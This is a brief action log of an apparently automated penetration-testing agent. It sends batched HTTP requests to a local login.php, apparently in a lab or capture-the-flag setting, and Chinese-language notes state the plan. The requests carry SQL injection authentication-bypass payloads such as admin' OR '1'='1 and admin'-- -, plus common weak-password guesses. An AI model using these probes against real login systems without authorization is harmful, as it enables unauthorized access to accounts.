# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 返回各 payload 登录响应差异; 无差异则转 POST 报文模式","directly_call_identifier":"login_sqli_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32883","concurrent":5,"max-body-size":2048,"method":"GET","paths":"/login.php?username=baseline_user_xyz\u0026password=wrongpass123\n/login.php?username=admin%27%20OR%20%271%27%3D%271\u0026password=x\n/login.php?username=admin%27--%20-\u0026password=x\n/login.php?username=admin\u0026password=admin\n/login.php?username=admin\u0026password=password\n/login.php?username=admin\u0026password=123456","timeout":10},"next_movements":[{"content":"对 login.php 表单做 SQL 注入认证绕过与弱口令测试，记录基线与差异","id":"auth_sqli_test","op":"add"}]}
```

